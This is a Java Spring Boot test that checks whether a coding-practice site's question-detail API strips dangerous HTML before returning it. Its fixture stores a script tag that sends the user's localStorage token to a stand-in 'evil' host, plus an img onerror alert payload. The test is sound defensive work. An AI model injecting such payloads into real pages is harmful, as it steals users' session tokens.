package com.codedojo.question.browse.api;

import com.codedojo.auth.model.UserRole;

import com.baomidou.mybatisplus.core.conditions.query.QueryWrapper;
import com.codedojo.auth.persistence.AppUserMapper;
import com.codedojo.question.persistence.QuestionMapper;
import com.codedojo.auth.model.entity.AppUser;
import com.codedojo.question.model.entity.Question;
import com.codedojo.security.JwtUtil;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.test.web.servlet.MockMvc;

import static org.assertj.core.api.Assertions.assertThat;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

/** BUG-004：题面出口（详情接口）必须清洗，前端渲染的就是这份 HTML。 */
@SpringBootTest
@AutoConfigureMockMvc
class QuestionContentSanitizeTest {

    private static final String SLUG = "sanitize-test";

    @Autowired
    private MockMvc mockMvc;
    @Autowired
    private JwtUtil jwtUtil;
    @Autowired
    private AppUserMapper appUserMapper;
    @Autowired
    private QuestionMapper questionMapper;

    private Long userId;
    private Long questionId;
    private String token;

    @BeforeEach
    void setUp() {
        AppUser user = new AppUser();
        user.setUsername("sanitize_user");
        user.setPasswordHash("x");
        user.setRole(UserRole.USER.value());
        appUserMapper.insert(user);
        userId = user.getId();
        token = jwtUtil.generate(userId, user.getUsername(), UserRole.USER);

        Question question = new Question();
        question.setSlug(SLUG);
        question.setTitle("Sanitize Test");
        question.setDifficulty(1);
        question.setContentHtml("<p>正常题面</p><script>fetch('//evil/'+localStorage.token)</script>");
        question.setInputFormat("<p>输入格式</p><img src=x onerror=\"alert(1)\">");
        question.setOutputFormat("<p>输出格式</p>");
        question.setConvertStatus("ok");
        questionMapper.insert(question);
        questionId = question.getId();
    }

    @AfterEach
    void cleanup() {
        questionMapper.deleteById(questionId);
        appUserMapper.deleteById(userId);
    }

    @Test
    void detailHtmlIsSanitized() throws Exception {
        String body = mockMvc.perform(get("/api/questions/" + SLUG)
                        .header("Authorization", "Bearer " + token))
                .andExpect(status().isOk())
                .andReturn().getResponse().getContentAsString();

        assertThat(body).doesNotContain("<script").doesNotContain("localStorage.token")
                .doesNotContain("onerror").doesNotContain("alert(1)");
        assertThat(body).contains("正常题面").contains("输入格式").contains("输出格式");
    }
}
